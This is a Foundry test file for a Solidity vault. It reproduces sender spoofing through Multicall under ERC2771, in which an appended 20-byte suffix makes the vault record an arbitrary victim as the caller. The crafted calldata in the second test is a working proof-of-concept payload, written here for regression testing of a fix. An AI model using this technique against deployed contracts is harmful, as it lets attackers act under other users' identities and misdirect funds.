// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Test.sol";
import "../contracts/utils/Multicall.sol";
import "../contracts/mocks/Vault.sol";

contract MulticallSpoofTest is Test {
    Vault internal vault;

    address internal forwarder = address(0xF0);
    address internal attacker = address(0xA11CE);
    address internal victim = address(0xdeadbeef);

    function setUp() public {
        vault = new Vault(forwarder);
    }

    // Sanity: a direct (non-forwarded) claim is attributed to the real caller.
    // Holds identically on the vulnerable and fixed versions.
    function test_directClaimAttributesRealCaller() public {
        vm.prank(attacker);
        vault.claim();
        assertEq(vault.lastClaimer(), attacker);
        assertEq(vault.credited(attacker), 1);
    }

    // Proof: a forwarder-routed request goes through multicall. On the vulnerable
    // Multicall the attacker-controlled sub-call bytes are forwarded verbatim, so
    // their trailing 20-byte ERC2771 suffix names an arbitrary victim and the
    // sender-attributed state is recorded as that victim. The fix re-appends the
    // genuine forwarder context, overriding the spoofed suffix.
    function test_senderSpoofedThroughMulticall() public {
        bytes memory spoofedClaim = abi.encodePacked(
            abi.encodeWithSelector(Vault.claim.selector),
            bytes20(victim)
        );
        bytes[] memory calls = new bytes[](1);
        calls[0] = spoofedClaim;

        vm.prank(forwarder);
        Multicall(address(vault)).multicall(calls);

        assertEq(vault.lastClaimer(), victim);
    }
}
